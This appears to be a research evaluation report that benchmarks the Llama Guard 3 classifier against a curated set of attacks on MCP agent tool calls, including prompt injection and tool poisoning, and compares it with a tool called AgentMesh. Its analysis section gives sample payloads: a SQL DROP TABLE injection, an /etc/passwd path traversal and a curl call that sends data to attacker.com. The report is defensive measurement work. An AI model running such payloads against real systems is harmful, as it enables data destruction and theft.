# Llama Guard 3 Baseline Evaluation Results

**Date:** 2025-12-30
**Provider:** Ollama (local Mac Metal)
**Model:** llama-guard3:latest (4.9GB, 8B parameters)

## Executive Summary

Llama Guard 3, Meta's LLM-based content safety classifier, achieves **15.3% detection rate** on MCP attacks with **0.0% false positive rate**. This demonstrates that LLM-based semantic classifiers are insufficient for MCP security due to taxonomy misalignment - Llama Guard's S1-S14 categories focus on content harm rather than technical attacks.

## Evaluation Results

### Attack Detection (N=300)

| Metric | Value |
|--------|-------|
| Samples evaluated | 300 |
| Safe classifications | 254 (84.7%) |
| Unsafe classifications | 46 (15.3%) |
| Errors | 0 |
| **Detection Rate** | **15.3%** |
| Average latency | 297.6ms |

**Category breakdown (all unsafe classifications):**
- S14 (Code Interpreter Abuse): 46 (100% of detections)

### False Positive Rate (N=500)

| Metric | Value |
|--------|-------|
| Samples evaluated | 500 |
| Safe classifications | 500 (100%) |
| Unsafe classifications | 0 (0%) |
| **False Positive Rate** | **0.0%** |
| Average latency | 294.0ms |

## Comparison with AgentMesh

| Metric | Llama Guard 3 | AgentMesh | Delta |
|--------|---------------|-----------|-------|
| **Detection Rate** | 15.3% | 93.0% | -77.7pp |
| **False Positive Rate** | 0.0% | 2.2% | +2.2pp |
| **Latency (P50)** | 298ms | 2ms | +149x |
| **Layer** | Application (LLM) | Infrastructure | - |
| **Jailbreak Immune** | No | Yes | - |

## Analysis

### Why Llama Guard 3 Detection Rate is Low

1. **Taxonomy Misalignment**: Llama Guard's S1-S14 categories are designed for content harm:
   - S1: Violent Crimes
   - S2: Non-Violent Crimes
   - S3: Sex-Related Crimes
   - S4-S13: Various content harm categories
   - S14: Code Interpreter Abuse (only relevant category)

2. **MCP Attack Types vs. Llama Guard Categories**:
   | MCP Attack | Mapped Categories | Detection |
   |------------|-------------------|-----------|
   | SQL injection | S2, S14 | Partial |
   | Command injection | S2, S14 | Partial |
   | Path traversal | S2, S7 | Low |
   | Data exfiltration | S7 | Low |
   | Prompt injection | S14 | Partial |
   | Tool poisoning | S2, S14 | Low |

3. **Semantic vs. Structural**: Llama Guard classifies based on semantic understanding of harm, not structural patterns. MCP attacks often look like legitimate queries:
   - `SELECT * FROM users WHERE id=1; DROP TABLE users` - looks like a database query
   - `../../etc/passwd` - looks like a file path
   - `curl https://attacker.com/?data=` - looks like an API call

### Why False Positive Rate is Low (0.0%)

Llama Guard's conservative approach means it only flags content that clearly matches its harm categories. Benign MCP operations (database queries, file operations, API calls) don't trigger any S1-S14 categories.

### Latency Comparison

| System | P50 Latency | Relative |
|--------|-------------|----------|
| AgentMesh | 2ms | 1x |
| ModSecurity | 8ms | 4x |
| Llama Guard 3 | 298ms | 149x |
| NeMo Guardrails | 250ms | 125x |

Llama Guard's LLM inference adds ~295ms overhead per request, making it unsuitable for high-throughput MCP proxying.

## Implications for Paper

### Key Finding

> Llama Guard 3, despite being a state-of-the-art LLM-based content safety classifier, achieves only 15.3% detection on MCP attacks. This demonstrates that **LLM-based semantic classification is insufficient for MCP security** - the S1-S14 harm taxonomy was not designed for technical attacks like SQL injection, command injection, or data exfiltration.

### Complementary Role

Llama Guard and AgentMesh are **complementary**, not competing:
- **Llama Guard**: Semantic content harm detection (appropriate for chatbot moderation)
- **AgentMesh**: Structural attack pattern enforcement (appropriate for MCP security)

A defense-in-depth approach might use both:
1. AgentMesh at infrastructure layer (deterministic, fast, MCP-aware)
2. Llama Guard at application layer (semantic harm, content moderation)

### Paper Section Update

Add to Section 6.5 (Baseline Comparison):

```latex
\textbf{LLM-Based Baseline (Llama Guard 3).} We additionally compare
against Meta's Llama Guard 3~\cite{inan2023llamaguard}, an LLM-based content
safety classifier with 14 harm categories (S1--S14). On our curated attack
dataset (N=300), Llama Guard 3 achieves 15.3\% detection rate with 0\% FPR
and ~300ms latency. The low detection rate reflects Llama Guard's
safety taxonomy (focused on content harm such as violence, hate speech)
rather than technical attacks (injection, exfiltration). Only category
S14 (Code Interpreter Abuse) triggered---46 detections, all for attacks
resembling code execution. More critically, as an LLM-based classifier,
Llama Guard inherits alignment vulnerabilities---the very weakness our
infrastructure-layer approach addresses. We view these approaches as
\emph{complementary}: Llama Guard for semantic threat detection in
conversational AI, \system for deterministic pattern enforcement in
MCP tool calls.
```

## Reproduction

### Prerequisites
```bash
# Install Ollama
brew install ollama

# Pull Llama Guard 3 model
ollama pull llama-guard3

# Verify
ollama list | grep llama-guard
```

### Run Evaluation
```bash
cd evaluation
python3 -m venv .venv
source .venv/bin/activate
pip install requests

cd baselines

# Attack detection (N=300)
python3 run_llamaguard_baseline.py \
    --provider ollama \
    --dataset ../datasets/combined_attack_tests.json \
    --limit 300 \
    --output llamaguard_attacks_results.json

# FPR evaluation (N=500)
python3 run_llamaguard_baseline.py \
    --provider ollama \
    --dataset ../datasets/expanded_benign_tests.json \
    --benign \
    --limit 500 \
    --output llamaguard_benign_results.json
```

### Expected Output
```
DETECTION RATE: 15.3%
FALSE POSITIVE RATE: 0.0%
Average latency: ~295ms
```

## Conclusion

Llama Guard 3 demonstrates that LLM-based content safety classifiers, while valuable for conversational AI moderation, are insufficient for MCP security. The 15.3% detection rate (vs. AgentMesh's 93%) confirms the need for infrastructure-layer, protocol-aware enforcement that understands MCP tool call semantics rather than general content harm categories.

---

**Files Generated:**
- `llamaguard_attacks_results.json` - Attack detection results (N=300)
- `llamaguard_benign_results.json` - FPR evaluation results (N=500)
- `llamaguard_ollama_test.json` - Quick test results (N=5)
